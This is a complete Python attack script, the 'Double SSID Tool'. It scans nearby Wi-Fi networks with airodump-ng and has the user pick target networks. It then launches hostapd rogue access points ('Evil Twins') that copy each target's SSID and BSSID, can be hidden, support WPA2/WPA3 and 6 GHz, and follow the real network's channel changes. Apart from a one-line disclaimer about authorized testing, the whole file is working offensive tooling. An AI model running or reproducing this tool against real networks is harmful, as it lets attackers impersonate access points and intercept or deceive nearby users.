#!/usr/bin/env python3
"""
================================================================================
Double_SSID_Tool (WPA2 / WPA2-WPA3 Mixed, 6 GHz Support & Freq Workaround)
================================================================================
Execution rights must be set: chmod +x Double_SSID_Tool_WPA2_WPA3.py
Start the script with: sudo python3 Double_SSID_Tool_WPA2_WPA3.py
FOR EDUCATIONAL PURPOSES AND AUTHORIZED SECURITY TESTS ONLY!
================================================================================
"""
import subprocess
import os
import time
import re
import threading
import signal
import shutil
import csv
import glob

# --- Configuration ---
CLONE_PASSWORD = "1234567a"
USE_MULTI_SSID = False  # Set to True if you want Multi-SSID grouping per channel/band
DEFAULT_COUNTRY_CODE = "PA"

# ---- hostapd Configuration Templates ----
HOSTAPD_CONF_TEMPLATE_PRIMARY = """\
interface={interface}
driver=nl80211
ssid={ssid}
ignore_broadcast_ssid={hidden_val}
hw_mode={hw_mode}
channel={channel}
bssid={bssid}
country_code={country_code}
ieee80211d=1
auth_algs=1
wpa=2
wpa_passphrase={password}
wpa_key_mgmt={wpa_key_mgmt}
rsn_pairwise=CCMP
wmm_enabled=1
ieee80211w={pmf}
{extra_params}"""

HOSTAPD_CONF_TEMPLATE_VIRTUAL = """\
bss={interface}_{index}
ssid={ssid}
ignore_broadcast_ssid={hidden_val}
bssid={bssid}
wpa=2
wpa_passphrase={password}
wpa_key_mgmt={wpa_key_mgmt}
rsn_pairwise=CCMP
ieee80211w={pmf}
{extra_params}"""

OUI_FILE_PATHS = [
    '/usr/share/ieee-oui/oui.txt',
    '/usr/share/hwdata/oui.txt',
    '/var/lib/ieee-data/oui.txt'
]


def get_hw_mode(channel):
    """Returns hostapd hw_mode: 'g' for 2.4 GHz, 'a' for 5/6 GHz."""
    return 'g' if channel <= 14 else 'a'


def get_op_class(is_6ghz, bandwidth_mhz=80):
    """Returns the hostapd op_class for 6 GHz channels."""
    if not is_6ghz:
        return None
    bw_map = {20: 131, 40: 132, 80: 133, 160: 134}
    return bw_map.get(bandwidth_mhz, 133)


def build_extra_params(is_6ghz, base_km, bandwidth_mhz=80, for_primary=True):
    """
    Builds band-specific radio/BSS extras and SAE parameters for hostapd:
    - 6 GHz: HE (802.11ax) + op_class on primary interface, sae_pwe=1 (H2E-only required) on all BSS.
    - 2.4/5 GHz: HT (ieee80211n=1) on primary interface; sae_require_mfp=1 + sae_pwe=2 (H2E + H&P) in Mixed-Mode.
    """
    lines = []
    if is_6ghz:
        if for_primary:
            op_class = get_op_class(is_6ghz, bandwidth_mhz)
            lines.extend([
                f"op_class={op_class}",
                "ieee80211ax=1",
                "he_su_beamformer=1",
                "he_su_beamformee=1",
                "he_mu_beamformer=1",
            ])
        lines.append("sae_pwe=1")
    else:
        if for_primary:
            lines.append("ieee80211n=1")
        if base_km == "WPA-PSK SAE":
            lines.extend([
                "sae_require_mfp=1",
                "sae_pwe=2",
            ])

    return ("\n".join(lines) + "\n") if lines else ""


def resolve_params(is_6ghz, base_km):
    """Ensures valid key management and PMF settings for 2.4/5 GHz and 6 GHz."""
    if is_6ghz:
        return "SAE", "2"
    if base_km == "WPA-PSK":
        return "WPA-PSK", "0"
    return "WPA-PSK SAE", "1"


def get_airodump_scan_args(include_6ghz=False, as_string=False):
    """
    Returns the airodump-ng scan arguments.
    Uses '--band abg' for normal scans.
    Uses '-C <frequencies>' as a workaround for 6GHz.
    """
    if not include_6ghz:
        return "--band abg" if as_string else ["--band", "abg"]

    freqs = []
    # 2.4 GHz
    for ch in range(1, 14):
        freqs.append(str(2407 + (5 * ch)))
    freqs.append("2484")

    # 5 GHz
    channels_5g = [
        36, 40, 44, 48, 52, 56, 60, 64,
        100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144,
        149, 153, 157, 161, 165
    ]
    for ch in channels_5g:
        freqs.append(str(5000 + (5 * ch)))

    # 6 GHz (Channels 1 to 233, step 4)
    for ch in range(1, 234, 4):
        freqs.append(str(5955 + (5 * (ch - 1))))

    freq_str = ",".join(freqs)
    return f"-C {freq_str}" if as_string else ["-C", freq_str]


def check_dependencies():
    deps = ['iw', 'ip', 'rfkill', 'airmon-ng', 'hostapd', 'airodump-ng', 'xterm']
    print("[*] Checking dependencies...")
    missing = [dep for dep in deps if not shutil.which(dep)]
    if missing:
        raise SystemExit(f"[-] Critical error: Missing required tools: {', '.join(missing)}")
    print("[+] All dependencies are satisfied.")


def check_root():
    if os.geteuid() != 0:
        raise SystemExit("[-] Error: This script must be run with sudo privileges.")


def prepare_system():
    print("[*] Preparing system for the attack...")
    subprocess.run(['rfkill', 'unblock', 'wifi'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(['airmon-ng', 'check', 'kill'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)
    print("[+] System is ready.")


def set_regulatory_domain(country_code):
    """Applies the chosen regulatory domain immediately so 5/6 GHz channels are unlocked."""
    subprocess.run(['iw', 'reg', 'set', country_code], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def cleanup_system():
    print("\n[*] Restarting network services...")
    subprocess.run(['systemctl', 'start', 'NetworkManager'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    print("[+] Network services have been restarted.")


def cleanup_temp_files(prefix):
    for path in glob.glob(f"/tmp/{prefix}*"):
        try:
            os.remove(path)
        except OSError:
            pass


def prompt_wpa_mode():
    """
    Asks user whether to use WPA2-PSK only or WPA2/WPA3 Mixed (WPA-PSK SAE).
    Returns: (label, key_mgmt_str)
    """
    print("\nSelect WPA security mode:")
    print("  1: WPA2 only (WPA2-PSK)")
    print("  2: WPA2 / WPA3 Mixed (WPA2-PSK + SAE)")
    choice = input("Select mode [1/2, default=1]: ").strip()
    if choice == '2':
        return "WPA2/WPA3 Mixed", "WPA-PSK SAE"
    return "WPA2 (PSK)", "WPA-PSK"


def prompt_country_code():
    """Prompts for ISO 3166-1 alpha-2 country code, defaulting to PA."""
    raw = input(f"[?] Country code [default={DEFAULT_COUNTRY_CODE}]: ").strip().upper()
    if not raw:
        return DEFAULT_COUNTRY_CODE
    if re.match(r'^[A-Z]{2}$', raw):
        return raw
    print(f"  [!] Invalid country code '{raw}'. Using default '{DEFAULT_COUNTRY_CODE}'.")
    return DEFAULT_COUNTRY_CODE


def prompt_adapter_choice(adapters, prompt_text, cache_6ghz=None, scan_iface=None):
    """Displays adapters and safely returns the selected index."""
    print("Available adapters:")
    for idx, iface in enumerate(adapters):
        if cache_6ghz is not None and iface['name'] in cache_6ghz:
            supports_6g = cache_6ghz[iface['name']]
        else:
            supports_6g = check_interface_6ghz_support(iface['name'])
            if cache_6ghz is not None:
                cache_6ghz[iface['name']] = supports_6g
        tag_6g = " [6GHz OK]" if supports_6g else ""
        scan_tag = " [SCAN IFACE]" if scan_iface and iface['name'] == scan_iface else ""
        print(f"  {idx}: {iface['name']:<10} | Chipset: {iface['chipset']}{tag_6g}{scan_tag}")

    while True:
        raw = input(prompt_text).strip()
        if raw.isdigit():
            idx = int(raw)
            if 0 <= idx < len(adapters):
                return idx
        print(f"  [!] Please enter a valid number between 0 and {len(adapters) - 1}.")


def load_oui_data():
    oui_data = {}
    for path in OUI_FILE_PATHS:
        try:
            with open(path, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    if '(hex)' in line:
                        parts = line.split(maxsplit=2)
                        if len(parts) >= 3:
                            oui_data[parts[0].replace('-', '').upper()] = parts[2].strip()
            if oui_data:
                print("[+] OUI database successfully loaded.")
                return oui_data
        except FileNotFoundError:
            continue
    print("[-] OUI database not found. Manufacturer info will not be displayed.")
    return None


def get_oui_manufacturer(bssid, oui_data):
    if not oui_data:
        return "N/A"
    oui_prefix = bssid.replace(':', '').upper()[:6]
    return oui_data.get(oui_prefix, "Unknown")


def find_wireless_interfaces():
    interfaces = []
    try:
        result = subprocess.check_output(['airmon-ng'], stderr=subprocess.DEVNULL).decode('utf-8')
        lines = result.splitlines()
        header_index = next(
            (i for i, line in enumerate(lines) if 'Interface' in line and 'Chipset' in line), -1
        )
        if header_index != -1:
            for line in lines[header_index + 1:]:
                parts = line.split()
                if len(parts) >= 4:
                    interfaces.append({'name': parts[1], 'chipset': ' '.join(parts[3:])})
        if interfaces:
            return interfaces
    except (FileNotFoundError, subprocess.CalledProcessError):
        pass

    print("[-] airmon-ng could not be used. Showing interface names only.")
    try:
        names = re.findall(
            r'Interface\s+([a-zA-Z0-9_-]+)',
            subprocess.check_output(['iw', 'dev'], stderr=subprocess.DEVNULL).decode('utf-8')
        )
        return [{'name': name, 'chipset': 'N/A'} for name in names]
    except (FileNotFoundError, subprocess.CalledProcessError):
        return []


def list_iw_interfaces():
    try:
        out = subprocess.check_output(['iw', 'dev'], stderr=subprocess.DEVNULL).decode('utf-8')
        return re.findall(r'Interface\s+([a-zA-Z0-9_-]+)', out)
    except Exception:
        return []


def check_interface_6ghz_support(interface):
    candidates = [interface]
    if interface.endswith("mon"):
        candidates.append(interface[:-3])
    else:
        candidates.append(f"{interface}mon")

    for candidate in candidates:
        try:
            result = subprocess.check_output(
                ['iw', 'dev', candidate, 'info'], stderr=subprocess.DEVNULL
            ).decode('utf-8')
            phy_match = re.search(r'wiphy\s+(\d+)', result)
            if phy_match:
                phy = f"phy{phy_match.group(1)}"
                channels_out = subprocess.check_output(
                    ['iw', phy, 'channels'], stderr=subprocess.DEVNULL
                ).decode('utf-8')
                if re.search(r'5955(\.0)?\s+MHz', channels_out, re.IGNORECASE):
                    return True
        except Exception:
            continue
    return False


def set_monitor_interface(interface):
    """
    Puts interface into monitor mode using airmon-ng so it gets the '<iface>mon' name
    (e.g., wlan0 -> wlan0mon). Returns the resulting monitor interface name or None.
    """
    mon_candidate = f"{interface}mon"
    print(f"[*] Putting {interface} into monitor mode ({mon_candidate})...")
    try:
        if interface.endswith("mon"):
            subprocess.run(['ip', 'link', 'set', interface, 'up'], check=True, stderr=subprocess.DEVNULL)
            return interface

        before_ifaces = set(list_iw_interfaces())
        subprocess.run(['rfkill', 'unblock', 'wifi'], stderr=subprocess.DEVNULL)
        res = subprocess.run(
            ['airmon-ng', 'start', interface],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True
        )
        time.sleep(0.5)

        after_ifaces = list_iw_interfaces()
        for candidate in [mon_candidate] + [i for i in after_ifaces if i not in before_ifaces and i.endswith("mon")]:
            if candidate in after_ifaces:
                subprocess.run(['ip', 'link', 'set', candidate, 'up'], stderr=subprocess.DEVNULL)
                print(f"[+] Monitor interface active: {candidate}")
                return candidate

        match = re.search(r'monitor mode vif enabled .* on \[[^\]]+\]([a-zA-Z0-9_-]+)', res.stdout or '')
        if match:
            mon_name = match.group(1)
            subprocess.run(['ip', 'link', 'set', mon_name, 'up'], stderr=subprocess.DEVNULL)
            print(f"[+] Monitor interface active: {mon_name}")
            return mon_name

        # Fallback if airmon-ng did not rename it
        subprocess.run(['ip', 'link', 'set', interface, 'down'], check=True, stderr=subprocess.DEVNULL)
        subprocess.run(['iw', 'dev', interface, 'set', 'type', 'monitor'], check=True, stderr=subprocess.DEVNULL)
        subprocess.run(['ip', 'link', 'set', interface, 'up'], check=True, stderr=subprocess.DEVNULL)
        return interface
    except subprocess.CalledProcessError:
        print(f"[-] Error setting monitor mode for {interface}.")
        return None


def ensure_interface_up(interface):
    print(f"[*] Activating interface {interface}...")
    try:
        subprocess.run(['rfkill', 'unblock', 'wifi'], stderr=subprocess.DEVNULL)
        subprocess.run(['ip', 'link', 'set', interface, 'up'], check=True, stderr=subprocess.DEVNULL)
        return True
    except subprocess.CalledProcessError:
        print(f"[-] Error activating {interface}.")
        return False


def prepare_adapter_for_ap(interface):
    """Stops monitor mode if active (handling <iface>mon) and resets interface to managed/up."""
    iface = interface
    if iface.endswith("mon"):
        base_name = iface[:-3]
        print(f"[*] Stopping monitor mode on {iface} -> {base_name}...")
        try:
            subprocess.run(['airmon-ng', 'stop', iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(0.3)
            check = subprocess.run(['ip', 'link', 'show', base_name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            if check.returncode == 0:
                print(f"[+] Interface reset to: {base_name}")
                iface = base_name
        except Exception:
            pass
    else:
        mon_sibling = f"{iface}mon"
        if mon_sibling in list_iw_interfaces():
            subprocess.run(['airmon-ng', 'stop', mon_sibling], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(0.3)

    try:
        subprocess.run(['ip', 'link', 'set', iface, 'down'], stderr=subprocess.DEVNULL)
        subprocess.run(['iw', 'dev', iface, 'set', 'type', 'managed'], stderr=subprocess.DEVNULL)
        subprocess.run(['ip', 'link', 'set', iface, 'up'], stderr=subprocess.DEVNULL)
        time.sleep(0.3)
    except Exception:
        pass
    return iface


def kill_proc_robust(p, interface_name=None, pkill_pattern=None):
    if p and p.poll() is None:
        try:
            os.killpg(os.getpgid(p.pid), signal.SIGTERM)
            for _ in range(10):
                if p.poll() is not None:
                    break
                time.sleep(0.1)
            if p.poll() is None:
                os.killpg(os.getpgid(p.pid), signal.SIGKILL)
        except ProcessLookupError:
            pass
    if interface_name:
        try:
            subprocess.run(
                ['pkill', '-9', '-f', f"hostapd_{re.escape(interface_name)}\\.conf"],
                stderr=subprocess.DEVNULL
            )
        except Exception:
            pass
    if pkill_pattern:
        try:
            subprocess.run(['pkill', '-9', '-f', pkill_pattern], stderr=subprocess.DEVNULL)
        except Exception:
            pass


def parse_airodump_csv(csv_path):
    access_points = []
    try:
        if not os.path.exists(csv_path):
            return []
        with open(csv_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.read().splitlines()
        ap_section_index = next((i for i, line in enumerate(lines) if 'BSSID, First time seen' in line), -1)
        if ap_section_index == -1:
            return []
        ap_lines = lines[ap_section_index + 1:]
        client_section_index = next((i for i, line in enumerate(ap_lines) if 'Station MAC, First time seen' in line), -1)
        if client_section_index != -1:
            ap_lines = ap_lines[:client_section_index]
        reader = csv.reader(ap_lines)
        for row in reader:
            try:
                if len(row) < 14:
                    continue
                bssid, channel, essid = row[0].strip(), row[3].strip(), row[13].strip()
                if re.match(r'^([0-9A-Fa-f]{2}:){5}([0-9A-Fa-f]{2})$', bssid) and channel.lstrip('-').isdigit():
                    access_points.append({'bssid': bssid, 'channel': int(channel), 'essid': essid})
            except (IndexError, ValueError):
                continue
    except Exception:
        pass
    return access_points


def select_targets_from_scan(monitor_interface, oui_data, scan_6ghz=False):
    scan_prefix = "/tmp/scan_init"
    cleanup_temp_files("scan_init")

    scan_args = get_airodump_scan_args(scan_6ghz)
    band_label = "2.4 / 5 / 6 GHz (Freq Workaround)" if scan_6ghz else "2.4 / 5 GHz"
    print(f"\n[*] Starting initial network scan ({band_label}) on {monitor_interface}...")

    airodump_cmd = [
        'xterm', '-geometry', '100x20', '-T', 'TARGET SELECTION SCANNER',
        '-e', 'airodump-ng'
    ] + scan_args + [
        '--write', scan_prefix, '--output-format', 'csv', monitor_interface
    ]

    print("[*] Scan is running in xterm. Close the window when you are done.")
    try:
        p = subprocess.Popen(airodump_cmd, preexec_fn=os.setsid)
        p.wait()
    except FileNotFoundError:
        raise SystemExit("[-] Error: 'xterm' not found.")

    found_aps = parse_airodump_csv(f"{scan_prefix}-01.csv")
    if not found_aps:
        raise SystemExit("[-] No networks found during scan.")

    print("\n--- Found Networks ---")
    for i, ap in enumerate(found_aps):
        essid_display = ap['essid'] or '<HIDDEN/EMPTY>'
        manufacturer = get_oui_manufacturer(ap['bssid'], oui_data)
        print(f"  {i}: BSSID: {ap['bssid']} | CH: {ap['channel']:<4} | ESSID: {essid_display:<20} | Manufacturer: {manufacturer}")

    selected_indices = input("\nSelect target numbers (e.g. '0,2'): ").split(',')
    selected_targets = []
    for index_str in selected_indices:
        try:
            index = int(index_str.strip())
            if 0 <= index < len(found_aps):
                selected_targets.append(dict(found_aps[index]))
        except ValueError:
            pass

    targets = []
    for target in selected_targets:
        print(f"\n--- Configuring Target: {target['bssid']} ---")
        target['original_bssid'] = target['bssid']

        default_essid = target['essid']
        if not default_essid:
            manual_ssid = input(f"  [?] Enter SSID for {target['bssid']} (hidden network): ").strip()
            target['ssid'] = manual_ssid or "Unknown"
        else:
            print(f"  Scanned ESSID: {default_essid}")
            manual_ssid = input(f"  [?] Override SSID manually? [Press Enter to keep '{default_essid}']: ").strip()
            target['ssid'] = manual_ssid if manual_ssid else default_essid

        make_hidden = input("  [?] Should the Evil Twin be a hidden network (<length: 0>)? [y/N]: ").strip().lower()
        target['hidden_val'] = '1' if make_hidden == 'y' else '0'
        if target['hidden_val'] == '1':
            print("  [+] Network will be broadcasted as HIDDEN.")

        new_bssid = input(f"  [?] Change BSSID? [Press Enter to keep {target['bssid']}]: ").strip()
        if new_bssid:
            if re.match(r'^([0-9A-Fa-f]{2}:){5}([0-9A-Fa-f]{2})$', new_bssid):
                target['bssid'] = new_bssid
                print(f"  [+] BSSID updated to: {new_bssid}")
            else:
                print("  [!] Invalid BSSID format! Keeping original.")

        new_channel = input(f"  [?] Change channel? [Press Enter to keep {target['channel']}]: ").strip()
        if new_channel:
            if new_channel.isdigit():
                target['channel'] = int(new_channel)
                print(f"  [+] Channel updated to: {target['channel']}")
            else:
                print("  [!] Invalid channel! Keeping original.")

        if scan_6ghz:
            ans = input("  [?] Is this a 6 GHz band target? (Wi-Fi 6E/7) [y/N]: ").strip().lower()
            target['is_6ghz'] = (ans == 'y')
            if target['is_6ghz']:
                print("  [i] 6 GHz requires WPA3-SAE (SAE + sae_pwe=1) with PMF required (ieee80211w=2).")
        else:
            target['is_6ghz'] = False

        if target['is_6ghz']:
            bw_input = input("  [?] Bandwidth for 6 GHz AP? [20 / 40 / 80 / 160, default=80]: ").strip()
            target['bandwidth_6ghz'] = int(bw_input) if bw_input in ('20', '40', '80', '160') else 80
            op_cls = get_op_class(True, target['bandwidth_6ghz'])
            print(f"  [+] 6 GHz bandwidth: {target['bandwidth_6ghz']} MHz (op_class={op_cls})")
        else:
            target['bandwidth_6ghz'] = 80

        targets.append(target)

    cleanup_temp_files("scan_init")
    return targets


def start_central_scanner(monitor_interface, scan_6ghz=False):
    scan_prefix = "/tmp/central_scan"
    cleanup_temp_files("central_scan")

    scan_args_str = get_airodump_scan_args(scan_6ghz, as_string=True)
    cmd = f"airodump-ng {scan_args_str} -w {scan_prefix} --output-format csv {monitor_interface}; read"
    args = ['xterm', '-geometry', '80x20', '-T', f'CENTRAL SCANNER ({monitor_interface})', '-e', 'bash', '-c', cmd]

    print(f"[*] Starting central scanner on {monitor_interface}...")
    return subprocess.Popen(args, preexec_fn=os.setsid)


def run_attack_thread(
    attack_interface,
    targets,
    stop_event,
    is_multi_ssid,
    enable_hopping,
    base_wpa_key_mgmt,
    country_code
):
    primary_target = targets[0]
    track_bssid = primary_target.get('original_bssid', primary_target['bssid']).lower()
    current_channel = primary_target['channel']
    hostapd_proc = None
    conf_file = f"/tmp/hostapd_{attack_interface}.conf"

    def update_ap(channel):
        nonlocal hostapd_proc
        kill_proc_robust(hostapd_proc, attack_interface)

        try:
            subprocess.run(['ip', 'link', 'set', attack_interface, 'down'], stderr=subprocess.DEVNULL)
            subprocess.run(['iw', 'dev', attack_interface, 'set', 'type', 'managed'], stderr=subprocess.DEVNULL)
            subprocess.run(['ip', 'link', 'set', attack_interface, 'up'], stderr=subprocess.DEVNULL)
            time.sleep(0.5)
        except Exception:
            pass

        is_6ghz = primary_target.get('is_6ghz', False)
        hw_mode = 'a' if is_6ghz else get_hw_mode(channel)
        bw_6ghz = primary_target.get('bandwidth_6ghz', 80)

        extra_cfg = build_extra_params(is_6ghz, base_wpa_key_mgmt, bw_6ghz, for_primary=True)
        eff_key_mgmt, pmf_val = resolve_params(is_6ghz, base_wpa_key_mgmt)

        conf_content = HOSTAPD_CONF_TEMPLATE_PRIMARY.format(
            interface=attack_interface,
            ssid=primary_target['ssid'],
            hidden_val=primary_target.get('hidden_val', '0'),
            hw_mode=hw_mode,
            channel=channel,
            bssid=primary_target['bssid'],
            country_code=country_code,
            password=CLONE_PASSWORD,
            wpa_key_mgmt=eff_key_mgmt,
            pmf=pmf_val,
            extra_params=extra_cfg
        )

        if is_multi_ssid:
            for i, target in enumerate(targets[1:]):
                t_is_6ghz = target.get('is_6ghz', False)
                t_extra_cfg = build_extra_params(
                    t_is_6ghz, base_wpa_key_mgmt, target.get('bandwidth_6ghz', 80), for_primary=False
                )
                t_key_mgmt, t_pmf_val = resolve_params(t_is_6ghz, base_wpa_key_mgmt)

                conf_content += "\n" + HOSTAPD_CONF_TEMPLATE_VIRTUAL.format(
                    interface=attack_interface,
                    index=i + 1,
                    ssid=target['ssid'],
                    hidden_val=target.get('hidden_val', '0'),
                    bssid=target['bssid'],
                    password=CLONE_PASSWORD,
                    wpa_key_mgmt=t_key_mgmt,
                    pmf=t_pmf_val,
                    extra_params=t_extra_cfg
                )

        with open(conf_file, "w", encoding="utf-8") as f:
            f.write(conf_content)

        ap_type = "Multi-SSID" if is_multi_ssid else "Single-SSID"
        print(
            f"[+] [{attack_interface}] Starting {ap_type} AP ({eff_key_mgmt}, PMF={pmf_val}, CC={country_code}) "
            f"on CH {channel} | Target: {primary_target['ssid']}"
        )

        cmd = f"hostapd {conf_file}; echo '[HOSTAPD STOPPED]'; read"
        args = ['xterm', '-geometry', '90x25', '-T', f'ATTACK: {attack_interface} (CH {channel})', '-e', 'bash', '-c', cmd]

        time.sleep(1)
        hostapd_proc = subprocess.Popen(args, preexec_fn=os.setsid)

    update_ap(current_channel)
    scan_file = "/tmp/central_scan-01.csv"

    try:
        while not stop_event.is_set():
            if enable_hopping:
                for _ in range(8):
                    if stop_event.is_set():
                        return
                    time.sleep(0.5)

                ap_list = None
                for _ in range(3):
                    ap_list = parse_airodump_csv(scan_file)
                    if ap_list:
                        break
                    time.sleep(0.5)

                if not ap_list:
                    continue

                found_target = next((ap for ap in ap_list if ap['bssid'].lower() == track_bssid), None)

                if found_target:
                    new_channel = found_target['channel']
                    if new_channel != current_channel:
                        print(f"[!] [{primary_target['ssid']}] Channel change detected: {current_channel} -> {new_channel}")
                        current_channel = new_channel
                        update_ap(current_channel)
            else:
                stop_event.wait(timeout=1.0)
    finally:
        kill_proc_robust(hostapd_proc, attack_interface)
        try:
            os.remove(conf_file)
        except Exception:
            pass


def main():
    print("\n" + "=" * 80)
    print(" Double SSID Attack Tool Setup")
    print("=" * 80)

    involved_interfaces = set()
    threads = []
    stop_event = threading.Event()
    central_scanner_proc = None
    cache_6ghz = {}

    try:
        check_root()
        check_dependencies()
        oui_data = load_oui_data()

        wpa_label, base_wpa_key_mgmt = prompt_wpa_mode()
        country_code = prompt_country_code()
        set_regulatory_domain(country_code)

        enable_hopping = input("[?] Enable channel tracking? [y/N]: ").strip().lower() == 'y'
        scan_6ghz = input("[?] Include 6 GHz band in scan? [y/N]: ").strip().lower() == 'y'
        if scan_6ghz:
            print("[i] 6 GHz scan enabled (Using Frequency Workaround).")

        print(f"[+] Configuration: Mode={wpa_label} ({base_wpa_key_mgmt}) | Country={country_code} | Tracking={enable_hopping}")

        prepare_system()

        all_ifaces = find_wireless_interfaces()
        if not all_ifaces:
            raise SystemExit("[-] No WiFi adapters found.")

        # Cache 6 GHz capabilities before interface names change via airmon-ng
        for iface in all_ifaces:
            cache_6ghz[iface['name']] = check_interface_6ghz_support(iface['name'])

        scan_idx = prompt_adapter_choice(
            all_ifaces,
            "Select adapter for scanner (monitor mode): ",
            cache_6ghz=cache_6ghz
        )
        selected_scan_iface = all_ifaces[scan_idx]['name']
        involved_interfaces.add(selected_scan_iface)

        mon_iface = set_monitor_interface(selected_scan_iface)
        if not mon_iface:
            raise SystemExit(f"[-] Failed to put {selected_scan_iface} into monitor mode.")
        involved_interfaces.add(mon_iface)

        targets = select_targets_from_scan(mon_iface, oui_data, scan_6ghz=scan_6ghz)
        if not targets:
            raise SystemExit("[-] No targets selected. Exiting.")

        # If channel tracking is enabled, keep scanner adapter dedicated (unless only 1 adapter exists).
        # If channel tracking is disabled, allow selecting ANY adapter (including the scanner adapter).
        if enable_hopping:
            available_attackers = [
                iface for iface in all_ifaces
                if iface['name'] not in (selected_scan_iface, mon_iface)
            ]
            if not available_attackers:
                print("\n[!] Only one adapter found. Reusing the scanner adapter for the attack.")
                print("[!] Channel tracking requires a dedicated second adapter. Disabling channel tracking.")
                enable_hopping = False
                available_attackers = all_ifaces.copy()
        else:
            available_attackers = all_ifaces.copy()

        if not available_attackers:
            raise SystemExit("[-] No adapters available for the attack interface.")

        attack_assignments = []

        if USE_MULTI_SSID:
            grouped = {}
            for t in targets:
                grouped.setdefault((t['channel'], t.get('is_6ghz', False)), []).append(t)

            for (channel, is_6ghz), group in grouped.items():
                band_str = "6 GHz" if is_6ghz else "2.4/5 GHz"
                print(f"\n--- Group Channel {channel} ({band_str}) ---")
                for t in group:
                    print(f"  Includes: {t['ssid']:<15} (BSSID: {t['bssid']})")

                if not available_attackers:
                    raise SystemExit("[-] Not enough adapters left for all groups.")

                idx = prompt_adapter_choice(
                    available_attackers,
                    "Select adapter for this group: ",
                    cache_6ghz=cache_6ghz,
                    scan_iface=selected_scan_iface
                )
                chosen = available_attackers.pop(idx)
                attack_assignments.append({'targets': group, 'adapter': chosen['name']})
                involved_interfaces.add(chosen['name'])
        else:
            for i, target in enumerate(targets):
                eff_km, eff_pmf = resolve_params(target.get('is_6ghz', False), base_wpa_key_mgmt)
                print(f"\n--- Target {i + 1} Configuration ---")
                print(f"  SSID:     {target['ssid']}")
                print(f"  BSSID:    {target['bssid']}")
                print(f"  Channel:  {target['channel']}")
                print(f"  Hidden:   {'Yes' if target.get('hidden_val') == '1' else 'No'}")
                print(f"  WPA Mode: {eff_km} (PMF={eff_pmf})")
                print(f"  Country:  {country_code}")
                if target.get('is_6ghz'):
                    op_cls = get_op_class(True, target.get('bandwidth_6ghz', 80))
                    print(f"  op_class: {op_cls}  (6 GHz / {target.get('bandwidth_6ghz', 80)} MHz)")

                if not available_attackers:
                    raise SystemExit("[-] Not enough adapters left for all targets.")

                idx = prompt_adapter_choice(
                    available_attackers,
                    "Select adapter for this target: ",
                    cache_6ghz=cache_6ghz,
                    scan_iface=selected_scan_iface
                )
                chosen = available_attackers.pop(idx)
                attack_assignments.append({'targets': [target], 'adapter': chosen['name']})
                involved_interfaces.add(chosen['name'])

        for assignment in attack_assignments:
            assignment['adapter'] = prepare_adapter_for_ap(assignment['adapter'])
            ensure_interface_up(assignment['adapter'])

        if enable_hopping:
            central_scanner_proc = start_central_scanner(mon_iface, scan_6ghz=scan_6ghz)
            print("[*] Waiting for scanner initialization (8s)...")
            time.sleep(8)
            if not os.path.exists("/tmp/central_scan-01.csv"):
                print("[!] WARNING: Scanner CSV not yet created. Waiting an additional 5s...")
                time.sleep(5)
        else:
            print("[*] Channel tracking disabled. Central scanner will not be started.")

        print("\n[+] Launching attacks...")
        for assignment in attack_assignments:
            is_multi = USE_MULTI_SSID and len(assignment['targets']) > 1
            t = threading.Thread(
                target=run_attack_thread,
                args=(
                    assignment['adapter'],
                    assignment['targets'],
                    stop_event,
                    is_multi,
                    enable_hopping,
                    base_wpa_key_mgmt,
                    country_code
                ),
                daemon=True
            )
            threads.append(t)
            t.start()
            time.sleep(1)

        print("\n[SUCCESS] Attack is running. Press Ctrl+C to stop.")
        while True:
            time.sleep(1)

    except KeyboardInterrupt:
        print("\n[!] Abort signal received. Stopping...")
    except Exception as e:
        print(f"\n[-] Unexpected error: {e}")
    finally:
        stop_event.set()
        if central_scanner_proc:
            kill_proc_robust(central_scanner_proc, pkill_pattern=r"airodump-ng.*central_scan")
        for t in threads:
            t.join(timeout=2)

        cleanup_temp_files("scan_init")
        cleanup_temp_files("central_scan")
        print("[*] Resetting WiFi interfaces...")
        for iface in sorted(involved_interfaces, key=lambda x: (not x.endswith("mon"), x)):
            try:
                prepare_adapter_for_ap(iface)
            except Exception:
                pass
        cleanup_system()
        print("[+] Done. Goodbye.")


if __name__ == "__main__":
    main()
